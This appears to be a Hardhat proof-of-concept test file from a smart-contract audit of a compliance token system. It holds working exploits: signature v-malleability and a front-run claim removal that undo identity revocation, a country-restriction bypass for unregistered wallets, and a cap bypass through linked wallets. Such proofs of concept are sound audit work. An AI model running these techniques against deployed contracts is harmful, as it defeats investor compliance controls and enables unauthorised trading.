import { expect } from "chai";
import { ethers } from "hardhat";
import { parseEther, Signature } from "ethers";
import { baseFixture, launch, buy, rawBuy, sell, COUNTRY, RESTRICTED } from "../../test/fixtures";
import { approveInvestor, createComplianceToken, keyOf } from "../../scripts/lib/deploy";

// Re-encode a 65-byte sig with v in {0,1} instead of {27,28}: same signer, different bytes.
const lowV = (sig: string) => {
  const b = ethers.getBytes(sig);
  const out = new Uint8Array(b);
  out[64] = b[64] - 27;
  return ethers.hexlify(out);
};

describe("PoC", () => {
  it("F1a: revoked identity regains verification on a linked wallet via v-malleated claim sigs", async () => {
    const f = await baseFixture();
    const l = await launch(f);
    const t = await l.token.getAddress();
    const desk = f.identity.desk.connect(f.admin);
    const reg = f.identity.identityRegistry;
    // investorA is approved; operator links a second wallet (outsider) to A's identity.
    await (await desk.linkWallet(f.investorA.address, f.outsider.address)).wait();
    expect(await reg.isVerified(f.outsider.address)).to.equal(true);
    const idAddr = await reg.identity(f.investorA.address);
    const id = await ethers.getContractAt("Identity", idAddr);
    // Capture the stored claims (public on-chain data) before revocation.
    const issuer = await f.identity.claimIssuer.getAddress();
    const stored: { topic: bigint; sig: string; data: string }[] = [];
    for (const topic of f.identity.topics) {
      const claimId = ethers.keccak256(ethers.AbiCoder.defaultAbiCoder().encode(["address", "uint256"], [issuer, topic]));
      const c = await id.getClaim(claimId);
      stored.push({ topic, sig: c[3], data: c[4] });
    }
    // Operator revokes investor A.
    await (await desk.revoke(f.investorA.address)).wait();
    expect(await reg.isVerified(f.investorA.address)).to.equal(false);
    expect(await reg.isVerified(f.outsider.address)).to.equal(false);
    expect(await reg.contains(f.outsider.address)).to.equal(true); // linked wallet still registered
    // Investor (management key on own identity) re-adds the claims with v-0/1 signatures.
    for (const s of stored) {
      await (await id.connect(f.investorA).addClaim(s.topic, 1, issuer, lowV(s.sig), s.data, "")).wait();
    }
    expect(await reg.isVerified(f.outsider.address)).to.equal(true);
    // Linked wallet trades as if never revoked.
    await buy(f, t, f.outsider, parseEther("1000"));
    expect(await l.token.balanceOf(f.outsider.address)).to.equal(parseEther("1000"));
  });

  it("F1b: front-running revoke with removeClaim leaves signatures unrevoked at the issuer", async () => {
    const f = await baseFixture();
    const desk = f.identity.desk.connect(f.admin);
    const reg = f.identity.identityRegistry;
    await (await desk.linkWallet(f.investorA.address, f.outsider.address)).wait();
    const idAddr = await reg.identity(f.investorA.address);
    const id = await ethers.getContractAt("Identity", idAddr);
    const issuer = await f.identity.claimIssuer.getAddress();
    const stored: any[] = [];
    for (const topic of f.identity.topics) {
      const claimId = ethers.keccak256(ethers.AbiCoder.defaultAbiCoder().encode(["address", "uint256"], [issuer, topic]));
      const c = await id.getClaim(claimId);
      stored.push({ topic, claimId, sig: c[3], data: c[4] });
      await (await id.connect(f.investorA).removeClaim(claimId)).wait(); // front-run
    }
    await (await desk.revoke(f.investorA.address)).wait();
    for (const s of stored) expect(await f.identity.claimIssuer.isClaimRevoked(s.sig)).to.equal(false);
    for (const s of stored) await (await id.connect(f.investorA).addClaim(s.topic, 1, issuer, s.sig, s.data, "")).wait();
    expect(await reg.isVerified(f.outsider.address)).to.equal(true);
  });

  it("F2: with requireVerification=false, an unregistered wallet (country 0) bypasses country restrictions", async () => {
    const f = await baseFixture();
    // A preset whose validator does not pin verification (Bounds.requireVerification = false).
    const v = await ethers.deployContract("ComplianceCurvePresetValidator", [{ expectedPresetId: 0, identityRegistry: ethers.ZeroAddress, requiredQuoteAsset: ethers.ZeroAddress, requireVerification: false }]);
    const impls = await f.openfour.core.getPresetImpls(f.openfour.presetId);
    await (await f.openfour.core.registerPreset(7n, { ...impls.toObject(), validator: await v.getAddress(), active: true, createEnabled: true })).wait();
    const l = await createComplianceToken(f.openfour.core, f.creator, f.admin, {
      presetId: 7n, name: "X", symbol: "X", maxSupply: parseEther("1000000000"), saleAmount: parseEther("800000000"),
      raiseAmount: parseEther("10"), quoteAsset: await f.openfour.wbnb.getAddress(),
      compliance: { identityRegistry: await f.identity.identityRegistry.getAddress(), requireVerification: false, restrictedCountries: [RESTRICTED] },
    });
    const t = await l.token.getAddress();
    await expect(rawBuy(f, t, f.investorD, parseEther("10"))).to.be.revertedWithCustomError(l.token, "ComplianceCountryRestricted");
    await buy(f, t, f.investorB, parseEther("10")); // unregistered -> country 0 -> allowed
    expect(await l.token.balanceOf(f.investorB.address)).to.equal(parseEther("10"));
  });

  it("F3: after sell-out, raised quote is stranded in the vault with no exit", async () => {
    const f = await baseFixture();
    const l = await createComplianceToken(f.openfour.core, f.creator, f.admin, {
      presetId: f.openfour.presetId, name: "Small", symbol: "SML",
      maxSupply: parseEther("2000"), saleAmount: parseEther("1000"), raiseAmount: parseEther("1"),
      quoteAsset: await f.openfour.wbnb.getAddress(),
      compliance: { identityRegistry: await f.identity.identityRegistry.getAddress(), maxBalance: parseEther("600") },
    });
    const t = await l.token.getAddress();
    await buy(f, t, f.investorA, parseEther("500"));
    await buy(f, t, f.investorC, parseEther("500"));
    expect(await l.vault.phase()).to.equal(5n);
    const locked = await f.openfour.wbnb.getFunction("balanceOf")(await l.vault.getAddress());
    console.log("      quote locked in vault:", ethers.formatEther(locked), "WBNB; tokens in vault:", ethers.formatEther(await l.token.balanceOf(await l.vault.getAddress())));
    expect(locked).to.be.gt(0n);
    await expect(sell(f, t, f.investorA, parseEther("1"))).to.be.revertedWithCustomError(f.openfour.core, "CoreErrBadPhase");
    await expect(f.openfour.core.getFunction("migrate")(t)).to.be.revertedWithCustomError(f.openfour.core, "CoreErrBadPhase");
  });

  it("F4: per-wallet caps: maxCumulativeBuy multiplied by a linked wallet of the same identity", async () => {
    const f = await baseFixture();
    const l = await launch(f, { trade: { maxCumulativeBuy: parseEther("1000") } });
    const t = await l.token.getAddress();
    await (await f.identity.desk.connect(f.admin).linkWallet(f.investorA.address, f.outsider.address)).wait();
    await buy(f, t, f.investorA, parseEther("1000"));
    await buy(f, t, f.outsider, parseEther("1000"));
    await (await l.token.connect(f.outsider).transfer(f.investorA.address, parseEther("1000"))).wait();
    expect(await l.token.balanceOf(f.investorA.address)).to.equal(parseEther("2000"));
  });
});
